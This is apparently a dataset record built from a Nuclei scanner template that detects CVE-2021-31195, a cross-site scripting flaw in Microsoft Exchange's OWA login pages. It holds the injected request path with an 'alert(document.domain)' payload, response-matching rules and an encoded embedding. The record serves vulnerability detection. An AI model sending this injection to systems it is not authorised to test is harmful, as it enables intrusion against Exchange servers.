# Slot: 4c0d5e486cebea1b
## Domain
security/nuclei/medium

## Invariant
Microsoft Exchange Server - Cross-Site Scripting

## Context
tags: cve2021, cve, microsoft, exchange, owa, xss, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2021/CVE-2021-31195.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/owa/auth/frowny.aspx?app=people&et=ServerError&esrc=MasterPage&te=\\&refurl=}}};alert(document.domain)//']

## Gate
- word part=body values=['alert(document.domain)//&et=ServerError', 'mail/bootr.ashx'] cond=and
- word part=header values=['text/html'] cond=or
- status part=body values=[500] cond=or

## Embedding
3eT6+BP5+QH3Axj4BwsIBfUKAgoIFAXY7QwH6/DI9ej4BRL/9fr+FBoI+Q726QAJ+wsk/vkNAvsHBe4IDgnEKA0T/+vo/PD0+xwXCf3fC/brAgT88gUCHBwG8/Yo9PD8HAvxfvQI9/sSAOntBwcBCBbj7PP59xH+BvkUAgEXDg7yCwj++QgJCAADE/4D+vvwBCECBfTtCiHk/uISEwMFAgv88TUGxQcTBwD1/gDkBvYGEgAP+PboGhMH+QQEBPLr7gcOFvUHC+00JfL/9AYG9wkE9w0EA+P49iAZA+4L74H1+QLv8wT8AgkcIfnL/gUM6/IC/+4FBA8RLfsD+QsBCeAFExoGCfv3+PnpCvIB4wkH/wv6KwMA9vT79hH36vINBBP1GvHxIPUJ8hbj/uggDPADBAIY9AAR+/rj5fkD+J8BDQ3q7g3f2wwSBAQFCRUi+Az98/5DHfz7+BcY+AH1DgkP/AgHDPru+PPwCfob7gjpBQTo9Q8D+u7x+hj2AAzr

## Metadata
- source: marked
- severity: medium
